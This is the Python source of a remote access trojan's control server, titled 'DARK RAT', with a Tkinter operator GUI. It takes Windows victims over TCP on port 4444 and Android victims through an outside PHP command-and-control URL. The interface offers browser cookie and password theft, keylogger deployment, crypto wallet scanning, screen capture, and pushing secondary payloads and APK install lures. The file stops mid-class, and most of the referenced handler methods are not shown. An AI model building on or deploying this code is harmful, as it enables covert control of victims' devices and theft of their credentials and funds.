#!/usr/bin/env python3
"""
Remote Administration Tool - Server
Similar to EggShell for Windows RDP Control
Now supports BOTH Windows (TCP) and Android (HTTP) connections!
"""

import socket
import threading
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog, simpledialog
import json
import base64
import os
from datetime import datetime
import sqlite3
from PIL import Image, ImageTk
import io
import requests
import time

# HTTP Backend Configuration
PHP_SERVER_URL = "https://mithilanchalswad.shop/app/c2_server.php"
PHP_SECONDARY_URL = "https://mithilanchalswad.shop/app/c2_secondary.php"
SECRET_KEY = "your_secret_key_here_change_me"
SECRET_KEY_SECONDARY = "secondary_payload_key_2024"
HTTP_POLL_INTERVAL = 3  # seconds

class RATServer:
    def __init__(self, host='0.0.0.0', port=4444):
        self.host = host
        self.port = port
        self.server_socket = None
        self.sessions = {}
        self.session_counter = 0
        self.running = False
        self.http_polling_thread = None
        
    def start_server(self):
        """Start listening for incoming connections (TCP + HTTP)"""
        try:
            # Start TCP server for Windows clients
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.port))
            self.server_socket.listen(5)
            self.running = True
            
            # Start TCP connection handler
            threading.Thread(target=self.accept_connections, daemon=True).start()
            
            # Start HTTP polling for Android clients
            self.http_polling_thread = threading.Thread(target=self.poll_http_sessions, daemon=True)
            self.http_polling_thread.start()
            
            return True
        except Exception as e:
            return str(e)
    
    def accept_connections(self):
        """Accept incoming connections from targets"""
        while self.running:
            try:
                client_socket, address = self.server_socket.accept()
                
                # Receive system info
                data = client_socket.recv(4096).decode('utf-8')
                if data:
                    system_info = json.loads(data)
                    
                    self.session_counter += 1
                    session_id = f"session_{self.session_counter}"
                    
                    self.sessions[session_id] = {
                        'socket': client_socket,
                        'address': address,
                        'info': system_info,
                        'connected_at': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    }
                    
                    if hasattr(self, 'gui_callback'):
                        self.gui_callback('new_session', session_id)
                        
            except Exception as e:
                if self.running:
                    print(f"Error accepting connection: {e}")
    
    def poll_http_sessions(self):
        """Poll PHP backend for Android HTTP sessions + Secondary payloads"""
        while self.running:
            try:
                # ===== POLL MAIN APK SESSIONS =====
                response = requests.get(
                    f"{PHP_SERVER_URL}?action=list_sessions&key={SECRET_KEY}",
                    timeout=5
                )
                
                if response.status_code == 200:
                    data = response.json()
                    sessions = data.get('sessions', [])
                    
                    for session in sessions:
                        device_id = session['device_id']
                        session_id = f"android_{device_id}"
                        
                        # Add new session or update existing
                        if session_id not in self.sessions:
                            device_info = session['device_info']
                            
                            self.sessions[session_id] = {
                                'type': 'http',  # Mark as HTTP session
                                'device_id': device_id,
                                'address': (session.get('ip', 'Unknown'), 'HTTP'),
                                'info': device_info,
                                'connected_at': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                            }
                            
                            if hasattr(self, 'gui_callback'):
                                self.gui_callback('new_session', session_id)
                    
                    # Remove sessions that are no longer active
                    active_device_ids = {s['device_id'] for s in sessions}
                    to_remove = []
                    for sid in self.sessions.keys():
                        if sid.startswith('android_'):
                            dev_id = sid.replace('android_', '')
                            if dev_id not in active_device_ids:
                                to_remove.append(sid)
                    
                    for sid in to_remove:
                        if sid in self.sessions:
                            del self.sessions[sid]
                            if hasattr(self, 'gui_callback'):
                                self.gui_callback('session_closed', sid)
                
                # ===== POLL SECONDARY PAYLOAD SESSIONS =====
                try:
                    response_secondary = requests.get(
                        f"{PHP_SECONDARY_URL}?action=list_sessions&key={SECRET_KEY_SECONDARY}",
                        timeout=5
                    )
                    
                    if response_secondary.status_code == 200:
                        data_sec = response_secondary.json()
                        sessions_sec = data_sec.get('sessions', [])
                        
                        for session in sessions_sec:
                            device_id = session['device_id']
                            session_id = f"secondary_{device_id}"
                            
                            # Add new secondary session
                            if session_id not in self.sessions:
                                device_info = session['device_info']
                                device_info['type'] = 'Secondary Payload'  # Mark as secondary
                                
                                self.sessions[session_id] = {
                                    'type': 'secondary',  # Mark as secondary payload
                                    'device_id': device_id,
                                    'address': (session.get('ip', 'Unknown'), 'Secondary'),
                                    'info': device_info,
                                    'connected_at': datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                                }
                                
                                if hasattr(self, 'gui_callback'):
                                    self.gui_callback('new_session', session_id)
                        
                        # Remove inactive secondary sessions
                        active_sec_ids = {s['device_id'] for s in sessions_sec}
                        to_remove_sec = []
                        for sid in self.sessions.keys():
                            if sid.startswith('secondary_'):
                                dev_id = sid.replace('secondary_', '')
                                if dev_id not in active_sec_ids:
                                    to_remove_sec.append(sid)
                        
                        for sid in to_remove_sec:
                            if sid in self.sessions:
                                del self.sessions[sid]
                                if hasattr(self, 'gui_callback'):
                                    self.gui_callback('session_closed', sid)
                except Exception as e_sec:
                    # Secondary polling failed, but don't crash main polling
                    pass
                
            except Exception as e:
                print(f"HTTP polling error: {e}")
            
            time.sleep(HTTP_POLL_INTERVAL)
    
    def send_command(self, session_id, command, timeout=10, large_data=False):
        """Send command to specific session (TCP, HTTP, or Secondary)"""
        if session_id not in self.sessions:
            return None
        
        session = self.sessions[session_id]
        session_type = session.get('type', 'tcp')
        
        try:
            if session_type == 'http':
                # HTTP session (Android APK)
                return self._send_http_command(session, command, timeout)
            elif session_type == 'secondary':
                # Secondary payload session
                return self._send_secondary_command(session, command, timeout)
            else:
                # TCP session (Windows)
                return self._send_tcp_command(session, command, timeout, large_data)
            
        except Exception as e:
            return f"Error: {str(e)}"
    
    def _send_tcp_command(self, session, command, timeout, large_data):
        """Send command via TCP socket (Windows)"""
        sock = session['socket']
        
        # Send command
        cmd_data = json.dumps({'cmd': command})
        sock.sendall(cmd_data.encode('utf-8') + b'\n')
        
        # Receive response
        response = b""
        sock.settimeout(timeout if not large_data else 60)
        buffer_size = 65536 if large_data else 4096
        
        while True:
            try:
                chunk = sock.recv(buffer_size)
                if not chunk:
                    break
                response += chunk
                if b'<<<END>>>' in response:
                    response = response.replace(b'<<<END>>>', b'')
                    break
            except socket.timeout:
                break
        
        return response.decode('utf-8', errors='ignore')
    
    def _send_http_command(self, session, command, timeout):
        """Send command via HTTP (Android)"""
        device_id = session['device_id']
        
        # Send command to PHP
        response = requests.post(
            f"{PHP_SERVER_URL}?action=send_command&key={SECRET_KEY}",
            json={
                'device_id': device_id,
                'command': command
            },
            timeout=5
        )
        
        if response.status_code != 200:
            return "[!] Failed to send command to device"
        
        # Wait for result (poll for timeout seconds)
        max_attempts = timeout
        for _ in range(max_attempts):
            time.sleep(1)
            
            result_response = requests.get(
                f"{PHP_SERVER_URL}?action=get_result&key={SECRET_KEY}&device_id={device_id}",
                timeout=5
            )
            
            if result_response.status_code == 200:
                result_data = result_response.json()
                result = result_data.get('result')
                
                if result:
                    return result
        
        return "[!] Timeout waiting for result"
    
    def _send_secondary_command(self, session, command, timeout):
        """Send command via HTTP to secondary payload"""
        device_id = session['device_id']
        
        # Send command to secondary PHP
        response = requests.post(
            f"{PHP_SECONDARY_URL}?action=send_command&key={SECRET_KEY_SECONDARY}",
            json={
                'device_id': device_id,
                'command': command
            },
            timeout=5
        )
        
        if response.status_code != 200:
            return "[!] Failed to send command to secondary payload"
        
        # Wait for result (poll for timeout seconds)
        max_attempts = timeout
        for _ in range(max_attempts):
            time.sleep(1)
            
            result_response = requests.get(
                f"{PHP_SECONDARY_URL}?action=get_result&key={SECRET_KEY_SECONDARY}&device_id={device_id}",
                timeout=5
            )
            
            if result_response.status_code == 200:
                result_data = result_response.json()
                result = result_data.get('result')
                
                if result:
                    return result + "<<<END>>>"
        
        return "[!] Timeout waiting for result"
    
    def close_session(self, session_id):
        """Close specific session"""
        if session_id in self.sessions:
            try:
                self.sessions[session_id]['socket'].close()
            except:
                pass
            del self.sessions[session_id]
    
    def stop_server(self):
        """Stop the server"""
        self.running = False
        if self.server_socket:
            self.server_socket.close()
        
        for session_id in list(self.sessions.keys()):
            self.close_session(session_id)


class RATGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("⚡ DARK RAT | Remote Access Terminal v2.0")
        self.root.geometry("1200x900")
        self.root.minsize(1000, 700)  # Minimum window size
        self.root.configure(bg='#0a0a0a')
        
        self.server = RATServer()
        self.server.gui_callback = self.handle_server_event
        self.current_session = None
        
        self.setup_gui()
        
    def setup_gui(self):
        """Setup the GUI layout with dark hacker theme"""
        
        # Configure dark theme
        self.root.configure(bg='#0a0a0a')
        
        # Create custom dark style
        style = ttk.Style()
        style.theme_use('clam')
        
        # Dark theme colors
        style.configure('TFrame', background='#0a0a0a')
        style.configure('TLabel', background='#0a0a0a', foreground='#00ff00', font=('Consolas', 9))
        style.configure('TLabelframe', background='#0a0a0a', foreground='#00ff41', borderwidth=2)
        style.configure('TLabelframe.Label', background='#0a0a0a', foreground='#00ff41', font=('Consolas', 10, 'bold'))
        
        style.configure('TButton', 
                       background='#1a1a1a', 
                       foreground='#00ff00',
                       borderwidth=1,
                       font=('Consolas', 9, 'bold'))
        style.map('TButton',
                 background=[('active', '#2a2a2a')],
                 foreground=[('active', '#00ff41')])
        
        style.configure('TEntry',
                       fieldbackground='#1a1a1a',
                       foreground='#00ff00',
                       insertcolor='#00ff00')
        
        style.configure('TNotebook', background='#0a0a0a', borderwidth=0)
        style.configure('TNotebook.Tab', 
                       background='#1a1a1a',
                       foreground='#00ff00',
                       padding=[10, 5],
                       font=('Consolas', 9, 'bold'))
        style.map('TNotebook.Tab',
                 background=[('selected', '#0a0a0a')],
                 foreground=[('selected', '#00ff41')])
        
        style.configure('Treeview',
                       background='#0a0a0a',
                       foreground='#00ff00',
                       fieldbackground='#0a0a0a',
                       font=('Consolas', 9))
        style.configure('Treeview.Heading',
                       background='#1a1a1a',
                       foreground='#00ff41',
                       font=('Consolas', 9, 'bold'))
        style.map('Treeview',
                 background=[('selected', '#1a4a1a')],
                 foreground=[('selected', '#00ff41')])
        
        # Menu Bar with dark theme
        menubar = tk.Menu(self.root, bg='#1a1a1a', fg='#00ff00', activebackground='#2a2a2a', activeforeground='#00ff41')
        self.root.config(menu=menubar)
        
        file_menu = tk.Menu(menubar, tearoff=0, bg='#1a1a1a', fg='#00ff00', activebackground='#2a2a2a', activeforeground='#00ff41')
        menubar.add_cascade(label="File", menu=file_menu)
        file_menu.add_command(label="Generate Payload", command=self.generate_payload)
        file_menu.add_separator()
        file_menu.add_command(label="Exit", command=self.root.quit)
        
        # Top Frame - Server Control
        top_frame = ttk.LabelFrame(self.root, text="⚡ SERVER CONTROL", padding=10)
        top_frame.pack(fill='x', padx=10, pady=5)
        
        ttk.Label(top_frame, text="Host:").grid(row=0, column=0, padx=5)
        self.host_entry = ttk.Entry(top_frame, width=15)
        self.host_entry.insert(0, "0.0.0.0")
        self.host_entry.grid(row=0, column=1, padx=5)
        
        ttk.Label(top_frame, text="Port:").grid(row=0, column=2, padx=5)
        self.port_entry = ttk.Entry(top_frame, width=10)
        self.port_entry.insert(0, "4444")
        self.port_entry.grid(row=0, column=3, padx=5)
        
        self.start_btn = ttk.Button(top_frame, text="Start Server", command=self.start_server)
        self.start_btn.grid(row=0, column=4, padx=5)
        
        self.stop_btn = ttk.Button(top_frame, text="Stop Server", command=self.stop_server, state='disabled')
        self.stop_btn.grid(row=0, column=5, padx=5)
        
        self.status_label = tk.Label(top_frame, text="🔴 OFFLINE | SERVER STOPPED", 
                                     bg='#0a0a0a', fg='#ff0000', font=('Consolas', 10, 'bold'))
        self.status_label.grid(row=0, column=6, padx=20)
        
        # Middle Frame - Sessions and Commands
        middle_frame = ttk.PanedWindow(self.root, orient='horizontal')
        middle_frame.pack(fill='both', expand=True, padx=10, pady=5)
        
        # Left Panel - Sessions List
        left_panel = ttk.LabelFrame(middle_frame, text="🎯 ACTIVE SESSIONS", padding=5)
        middle_frame.add(left_panel, weight=1)
        
        # Sessions Treeview
        self.sessions_tree = ttk.Treeview(left_panel, columns=('IP', 'OS', 'User', 'Time'), show='tree headings')
        self.sessions_tree.heading('#0', text='Session')
        self.sessions_tree.heading('IP', text='IP Address')
        self.sessions_tree.heading('OS', text='OS')
        self.sessions_tree.heading('User', text='User')
        self.sessions_tree.heading('Time', text='Connected')
        
        self.sessions_tree.column('#0', width=100)
        self.sessions_tree.column('IP', width=120)
        self.sessions_tree.column('OS', width=80)
        self.sessions_tree.column('User', width=100)
        self.sessions_tree.column('Time', width=140)
        
        self.sessions_tree.pack(fill='both', expand=True)
        self.sessions_tree.bind('<<TreeviewSelect>>', self.on_session_select)
        
        # Right Panel - Command Interface with Scrollbar
        right_panel_container = ttk.Frame(middle_frame)
        middle_frame.add(right_panel_container, weight=3)
        
        # Create canvas and scrollbar with dark theme
        canvas = tk.Canvas(right_panel_container, bg='#0a0a0a', highlightthickness=0, bd=0)
        scrollbar = tk.Scrollbar(right_panel_container, orient="vertical", command=canvas.yview,
                                bg='#1a1a1a', troughcolor='#0a0a0a', activebackground='#2a2a2a',
                                width=12)
        scrollable_frame = ttk.Frame(canvas)
        
        scrollable_frame.bind(
            "<Configure>",
            lambda e: canvas.configure(scrollregion=canvas.bbox("all"))
        )
        
        canvas.create_window((0, 0), window=scrollable_frame, anchor="nw")
        canvas.configure(yscrollcommand=scrollbar.set)
        
        canvas.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")
        
        # Enable mouse wheel scrolling
        def _on_mousewheel(event):
            canvas.yview_scroll(int(-1*(event.delta/120)), "units")
        canvas.bind_all("<MouseWheel>", _on_mousewheel)
        
        # Use scrollable_frame as right_panel
        right_panel = scrollable_frame
        
        # Session Info
        info_frame = ttk.Frame(right_panel)
        info_frame.pack(fill='x', pady=5)
        
        self.session_info_label = tk.Label(info_frame, text="⚠️ NO SESSION SELECTED", 
                                          bg='#0a0a0a', fg='#ff8800', 
                                          font=('Consolas', 10, 'bold'))
        self.session_info_label.pack()
        
        # Tabbed Terminal Interface
        terminal_frame = ttk.Frame(right_panel)
        terminal_frame.pack(fill='both', expand=True, pady=5)
        
        # Create notebook for terminal tabs
        self.terminal_notebook = ttk.Notebook(terminal_frame)
        self.terminal_notebook.pack(fill='both', expand=True)
        
        # Terminal tabs storage
        self.terminal_tabs = {}
        self.terminal_counter = 1
        
        # Create first terminal tab
        self.create_terminal_tab()
        
        # Add "New Terminal" button at the top
        btn_frame = ttk.Frame(right_panel)
        btn_frame.pack(fill='x', pady=5)
        
        ttk.Button(btn_frame, text="➕ New Terminal Tab", 
                  command=self.create_terminal_tab).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="❌ Close Tab", 
                  command=self.close_current_tab).pack(side='left', padx=5)
        
        # 🎮 DYNAMIC BUTTON CONTAINER (Buttons loaded based on session type)
        self.buttons_container = ttk.Frame(right_panel)
        self.buttons_container.pack(fill='both', expand=False, pady=5, before=terminal_frame)
        
        # Initial state - show welcome message
        welcome_label = tk.Label(self.buttons_container, 
                                text="⚡ SELECT A SESSION TO BEGIN ⚡\n\n"
                                     "📱 Android Sessions → Android Interface\n"
                                     "🪟 Windows Sessions → Windows Interface",
                                bg='#0a0a0a', fg='#00ffff',
                                font=('Consolas', 11, 'bold'),
                                pady=20)
        welcome_label.pack(fill='both', expand=True)
        
        # OLD STATIC BUTTONS REMOVED - NOW DYNAMIC!
        # (Buttons will be loaded dynamically when session is selected)
    
    def open_file_manager(self):
        """Open dual-pane file manager window"""
        try:
            if not hasattr(self, 'current_session') or not self.current_session:
                messagebox.showwarning("No Session", "Please select a session first!")
                return
            
            self.log_output("\n[*] Opening File Manager...\n")
            # Create file manager window
            FileManagerWindow(self, self.current_session)
            self.log_output("[+] File Manager opened!\n")
        except Exception as e:
            self.log_output(f"[!] Error opening File Manager: {str(e)}\n")
            messagebox.showerror("Error", f"Failed to open File Manager:\n{str(e)}")
    
    def start_server(self):
        """Start the RAT server"""
        host = self.host_entry.get()
        port = int(self.port_entry.get())
        
        self.server.host = host
        self.server.port = port
        
        result = self.server.start_server()
        
        if result == True:
            self.status_label.config(text=f"🟢 ONLINE | LISTENING ON {host}:{port}", fg="#00ff41")
            self.start_btn.config(state='disabled')
            self.stop_btn.config(state='normal')
            self.log_output(f"[+] Server started on {host}:{port}\n")
        else:
            messagebox.showerror("Error", f"Failed to start server: {result}")
    
    def stop_server(self):
        """Stop the RAT server"""
        self.server.stop_server()
        self.status_label.config(text="🔴 OFFLINE | SERVER STOPPED", fg="#ff0000")
        self.start_btn.config(state='normal')
        self.stop_btn.config(state='disabled')
        self.sessions_tree.delete(*self.sessions_tree.get_children())
        self.log_output("[!] Server stopped\n")
    
    def handle_server_event(self, event_type, data):
        """Handle events from server"""
        if event_type == 'new_session':
            self.root.after(0, self.update_sessions_list)
            self.root.after(0, lambda: self.log_output(f"[+] New session: {data}\n"))
    
    def update_sessions_list(self):
        """Update the sessions treeview with IP grouping"""
        self.sessions_tree.delete(*self.sessions_tree.get_children())
        
        # Group sessions by IP address
        ip_groups = {}
        for session_id, session_data in self.server.sessions.items():
            ip = session_data['address'][0]
            if ip not in ip_groups:
                ip_groups[ip] = []
            ip_groups[ip].append((session_id, session_data))
        
        # Add grouped sessions to tree
        for ip, sessions in ip_groups.items():
            if len(sessions) == 1:
                # Single session - add directly
                session_id, session_data = sessions[0]
                info = session_data['info']
                
                # Add root indicator to OS if rooted
                os_display = info.get('os', 'Unknown')
                if info.get('root_granted'):
                    os_display = f"🔓 {os_display}"
                elif info.get('root_available'):
                    os_display = f"🔒 {os_display}"
                
                self.sessions_tree.insert('', 'end', session_id,
                                        text=session_id,
                                        values=(
                                            ip,
                                            os_display,
                                            info.get('user', 'Unknown'),
                                            session_data['connected_at']
                                        ))
            else:
                # Multiple sessions - create parent group
                parent_id = f"ip_{ip.replace('.', '_')}"
                self.sessions_tree.insert('', 'end', parent_id,
                                        text=f"📍 {ip} ({len(sessions)} sessions)",
                                        values=(ip, '', '', ''),
                                        open=False)
                
                # Add child sessions
                for session_id, session_data in sessions:
                    info = session_data['info']
                    
                    # Add root indicator to OS if rooted
                    os_display = info.get('os', 'Unknown')
                    if info.get('root_granted'):
                        os_display = f"🔓 {os_display}"
                    elif info.get('root_available'):
                        os_display = f"🔒 {os_display}"
                    
                    self.sessions_tree.insert(parent_id, 'end', session_id,
                                            text=f"  └─ {session_id}",
                                            values=(
                                                '',
                                                os_display,
                                                info.get('user', 'Unknown'),
                                                session_data['connected_at']
                                            ))
    
    def on_session_select(self, event):
        """Handle session selection (supports IP groups)"""
        selection = self.sessions_tree.selection()
        if not selection:
            return
        
        selected_id = selection[0]
        
        # Check if it's an IP group (parent) or individual session
        if selected_id.startswith('ip_'):
            # It's a parent IP group - select first child session
            children = self.sessions_tree.get_children(selected_id)
            if children:
                selected_id = children[0]  # Select first session in group
                self.sessions_tree.selection_set(selected_id)
            else:
                return
        
        # Check if valid session exists
        if selected_id not in self.server.sessions:
            return
        
        self.current_session = selected_id
        session_data = self.server.sessions[self.current_session]
        info = session_data['info']
        
        # Build info text with root status
        root_indicator = ""
        if info.get('root_granted'):
            root_indicator = " | 🔓 ROOTED"
        elif info.get('root_available'):
            root_indicator = " | 🔒 ROOT AVAILABLE"
        
        info_text = f"🎯 SESSION: {self.current_session} | IP: {session_data['address'][0]} | OS: {info.get('os', 'Unknown')} | USER: {info.get('user', 'Unknown')}{root_indicator}"
        self.session_info_label.config(text=info_text, fg='#00ff41')
        
        # Log root status
        if info.get('root_granted'):
            self.log_output(f"\n[*] Selected session: {self.current_session}\n")
            self.log_output(f"[✓] Device has ROOT ACCESS - Enhanced features available!\n")
        elif info.get('root_available'):
            self.log_output(f"\n[*] Selected session: {self.current_session}\n")
            self.log_output(f"[i] Root detected but not granted - Limited features\n")
        else:
            self.log_output(f"\n[*] Selected session: {self.current_session}\n")
        
        # 🚀 DYNAMIC INTERFACE LOADING - Load context-aware buttons
        session_type = session_data.get('type', 'tcp')
        
        if self.current_session.startswith('android_') or self.current_session.startswith('secondary_') or session_type in ['http', 'secondary']:
            # Android or Secondary session - load Android interface
            if not hasattr(self, 'current_session_type') or self.current_session_type != 'android':
                self.log_output("[*] Loading Android interface...\n")
                self.load_android_interface()
                self.current_session_type = 'android'
        else:
            # Windows session - load Windows interface
            if not hasattr(self, 'current_session_type') or self.current_session_type != 'windows':
                self.log_output("[*] Loading Windows interface...\n")
                self.load_windows_interface()
                self.current_session_type = 'windows'
    
    # ═══════════════════════════════════════════════════════════════════
    # 🎮 DYNAMIC INTERFACE LOADING METHODS
    # ═══════════════════════════════════════════════════════════════════
    
    def load_windows_interface(self):
        """Load Windows-specific buttons (COMPACT & MODERN)"""
        # Clear existing buttons
        if hasattr(self, 'buttons_container'):
            for widget in self.buttons_container.winfo_children():
                widget.destroy()
        
        # 🪟 WINDOWS QUICK COMMANDS
        quick_frame = ttk.LabelFrame(self.buttons_container, text="⚡ QUICK COMMANDS", padding=5)
        quick_frame.pack(fill='x', pady=3)
        
        commands = [
            ("💻 System", "systeminfo"),
            ("🌐 IP Config", "ipconfig /all"),
            ("👥 Users", "net user"),
            ("📊 Processes", "tasklist"),
            ("🔧 Services", "net start"),
            ("🌍 Network", "netstat -an"),
        ]
        
        for i, (label, cmd) in enumerate(commands):
            ttk.Button(quick_frame, text=label,
                      command=lambda c=cmd: self.send_quick_command(c)).grid(
                          row=i//5, column=i%5, padx=2, pady=2, sticky='ew')
        
        for col in range(5):
            quick_frame.grid_columnconfigure(col, weight=1, uniform="group1")
        
        # 🍪 COOKIE GRABBER
        cookie_frame = ttk.LabelFrame(self.buttons_container, text="🍪 COOKIE GRABBER (Auto JSON + Netscape)", padding=5)
        cookie_frame.pack(fill='x', pady=3)
        
        cookies = [
            ("🔵 Chrome", self.grab_chrome_cookies),
            ("🔷 Edge", self.grab_edge_cookies),
            ("🦊 Firefox", self.grab_firefox_cookies),
            ("📦 All Browsers", self.grab_all_cookies),
        ]
        
        for i, (label, cmd) in enumerate(cookies):
            ttk.Button(cookie_frame, text=label, command=cmd).grid(
                row=i//5, column=i%5, padx=2, pady=2, sticky='ew')
        
        for col in range(5):
            cookie_frame.grid_columnconfigure(col, weight=1, uniform="group2")
        
        # 💰 CRYPTO WALLETS
        wallet_frame = ttk.LabelFrame(self.buttons_container, text="💰 WALLET SCANNER", padding=5)
        wallet_frame.pack(fill='x', pady=3)
        
        wallets = [
            ("🔍 Scan", self.scan_crypto_wallets),
            ("📦 Extensions", self.scan_all_extensions),
            ("📋 Tracked", self.show_tracked_wallets),
        ]
        
        for i, (label, cmd) in enumerate(wallets):
            ttk.Button(wallet_frame, text=label, command=cmd).grid(
                row=0, column=i, padx=2, pady=2, sticky='ew')
        
        for col in range(3):
            wallet_frame.grid_columnconfigure(col, weight=1, uniform="group3")
        
        # 🖥️ SCREEN CAPTURE
        screen_frame = ttk.LabelFrame(self.buttons_container, text="🖥️ SCREEN", padding=5)
        screen_frame.pack(fill='x', pady=3)
        
        screens = [
            ("📺 View", self.view_screen),
            ("🔄 Live", self.live_view),
            ("📸 Shot", self.take_screenshot),
        ]
        
        for i, (label, cmd) in enumerate(screens):
            ttk.Button(screen_frame, text=label, command=cmd).grid(
                row=0, column=i, padx=2, pady=2, sticky='ew')
        
        for col in range(3):
            screen_frame.grid_columnconfigure(col, weight=1, uniform="group4")
        
        # 🕵️ KEYLOGGER & PASSWORDS
        spy_frame = ttk.LabelFrame(self.buttons_container, text="🕵️ KEYLOGGER & PASSWORDS", padding=5)
        spy_frame.pack(fill='x', pady=3)
        
        spies = [
            ("🚀 Deploy", self.deploy_keylogger),
            ("📥 Download", self.get_keylog),
            ("✨ Format", self.format_keylog),
            ("🗑️ Clear", self.clear_keylog),
            ("🔑 Chrome", self.extract_chrome_passwords),
            ("🔑 Edge", self.extract_edge_passwords),
            ("🔑 All", self.extract_all_passwords),
        ]
        
        for i, (label, cmd) in enumerate(spies):
            ttk.Button(spy_frame, text=label, command=cmd).grid(
                row=i//5, column=i%5, padx=2, pady=2, sticky='ew')
        
        for col in range(5):
            spy_frame.grid_columnconfigure(col, weight=1, uniform="group5")
        
        # 📁 FILE MANAGER
        file_frame = ttk.LabelFrame(self.buttons_container, text="📁 FILE MANAGER", padding=5)
        file_frame.pack(fill='x', pady=3)
        
        ttk.Button(file_frame, text="📂 Open File Manager",
                  command=self.open_file_manager).pack(fill='x', padx=2, pady=2)
    
    def load_android_interface(self):
        """Load Android-specific buttons (CLEAN & SIMPLE)"""
        # Clear existing buttons
        if hasattr(self, 'buttons_container'):
            for widget in self.buttons_container.winfo_children():
                widget.destroy()
        
        # 💰 CRYPTO WALLET SCANNER (Main Feature)
        wallet_frame = ttk.LabelFrame(self.buttons_container, text="💰 CRYPTO WALLET SCANNER", padding=5)
        wallet_frame.pack(fill='x', pady=3)
        
        wallets = [
            ("🔍 Scan Wallets", self.android_scan_wallets),
            ("📊 Wallet Details", self.android_wallet_details),
            ("💾 Export List", self.android_export_wallets),
            ("📦 List All Packages", self.android_list_all_packages),
        ]
        
        for i, (label, cmd) in enumerate(wallets):
            ttk.Button(wallet_frame, text=label, command=cmd).grid(
                row=0, column=i, padx=2, pady=2, sticky='ew')
        
        for col in range(4):
            wallet_frame.grid_columnconfigure(col, weight=1, uniform="group1")
        
        # 📁 FILE MANAGER
        file_frame = ttk.LabelFrame(self.buttons_container, text="📁 FILE MANAGER", padding=5)
        file_frame.pack(fill='x', pady=3)
        
        files = [
            ("📂 Open File Manager", self.open_file_manager),
            ("📁 Browse /sdcard/", self.android_file_browser),
        ]
        
        for i, (label, cmd) in enumerate(files):
            ttk.Button(file_frame, text=label, command=cmd).grid(
                row=0, column=i, padx=2, pady=2, sticky='ew')
        
        for col in range(2):
            file_frame.grid_columnconfigure(col, weight=1, uniform="group2")
        
        # 📥 APK MANAGEMENT
        apk_frame = ttk.LabelFrame(self.buttons_container, text="📥 APK MANAGEMENT", padding=5)
        apk_frame.pack(fill='x', pady=3)
        
        apks = [
            ("📥 Download APK", self.android_download_apk),
            ("🔔 Send Install Notification", self.android_send_install_notification),
            ("📋 View Logs", self.android_view_logs),
            ("🌐 Open URL", self.android_open_url),
        ]
        
        for i, (label, cmd) in enumerate(apks):
            ttk.Button(apk_frame, text=label, command=cmd).grid(
                row=0, column=i, padx=2, pady=2, sticky='ew')
        
        for col in range(4):
            apk_frame.grid_columnconfigure(col, weight=1, uniform="group3")
        
        # 🔧 SECONDARY PAYLOAD
        secondary_frame = ttk.LabelFrame(self.buttons_container, text="🔧 SECONDARY PAYLOAD", padding=5)
        secondary_frame.pack(fill='x', pady=3)
        
        secondary_cmds = [
            ("🚀 Deploy Secondary", self.android_deploy_secondary),
            ("✅ Check Status", self.android_check_secondary_status),
            ("🛑 Kill Secondary", self.android_kill_secondary),
        ]
        
        for i, (label, cmd) in enumerate(secondary_cmds):
            ttk.Button(secondary_frame, text=label, command=cmd).grid(
                row=0, column=i, padx=2, pady=2, sticky='ew')
        
        for col in range(3):
            secondary_frame.grid_columnconfigure(col, weight=1, uniform="group4")
    
    # Old methods removed - now using tab-based methods
    
    def send_quick_command(self, command):
        """Send a quick command from current tab"""
        tab_id = self.get_current_tab_id()
        if not tab_id or tab_id not in self.terminal_tabs:
            return
        
        if not self.current_session:
            messagebox.showwarning("Warning", "Please select a session first")
            return
        
        # Insert command into current tab's entry and execute
        tab = self.terminal_tabs[tab_id]
        tab['entry'].delete(0, tk.END)
        tab['entry'].insert(0, command)
        self.send_command_from_tab(tab_id)
    
    def create_terminal_tab(self):
        """Create a new terminal tab"""
        tab_name = f"Terminal {self.terminal_counter}"
        tab_id = f"term_{self.terminal_counter}"
        self.terminal_counter += 1
        
        # Create tab frame
        tab_frame = ttk.Frame(self.terminal_notebook)
        self.terminal_notebook.add(tab_frame, text=tab_name)
        
        # Output area
        output_text = scrolledtext.ScrolledText(tab_frame, wrap=tk.WORD, height=15, 
                                               bg='black', fg='lime', font=('Consolas', 9))
        output_text.pack(fill='both', expand=True, padx=5, pady=5)
        
        # Command frame
        cmd_frame = ttk.Frame(tab_frame)
        cmd_frame.pack(fill='x', padx=5, pady=5)
        
        ttk.Label(cmd_frame, text="Command:").pack(side='left', padx=5)
        
        cmd_entry = ttk.Entry(cmd_frame)
        cmd_entry.pack(side='left', fill='x', expand=True, padx=5)
        cmd_entry.bind('<Return>', lambda e: self.send_command_from_tab(tab_id))
        
        ttk.Button(cmd_frame, text="Send", 
                  command=lambda: self.send_command_from_tab(tab_id)).pack(side='left', padx=2)
        ttk.Button(cmd_frame, text="🚀 BG", 
                  command=lambda: self.send_background_from_tab(tab_id)).pack(side='left', padx=2)
        ttk.Button(cmd_frame, text="Clear", 
                  command=lambda: self.clear_tab_output(tab_id)).pack(side='left', padx=2)
        
        # Store tab widgets
        self.terminal_tabs[tab_id] = {
            'frame': tab_frame,
            'output': output_text,
            'entry': cmd_entry,
            'name': tab_name
        }
        
        # Switch to new tab
        self.terminal_notebook.select(tab_frame)
        
        # Log welcome message
        output_text.insert(tk.END, f"[+] {tab_name} initialized\n")
        output_text.insert(tk.END, f"[i] Connected to session: {self.current_session or 'None'}\n\n")
    
    def close_current_tab(self):
        """Close the currently active tab"""
        if len(self.terminal_tabs) <= 1:
            messagebox.showwarning("Warning", "Cannot close the last terminal tab!")
            return
        
        # Get current tab
        current_tab = self.terminal_notebook.select()
        if not current_tab:
            return
        
        # Find and remove tab
        for tab_id, tab_data in list(self.terminal_tabs.items()):
            if str(tab_data['frame']) == current_tab:
                self.terminal_notebook.forget(current_tab)
                del self.terminal_tabs[tab_id]
                break
    
    def get_current_tab_id(self):
        """Get the ID of the currently active tab"""
        current_tab = self.terminal_notebook.select()
        for tab_id, tab_data in self.terminal_tabs.items():
            if str(tab_data['frame']) == current_tab:
                return tab_id
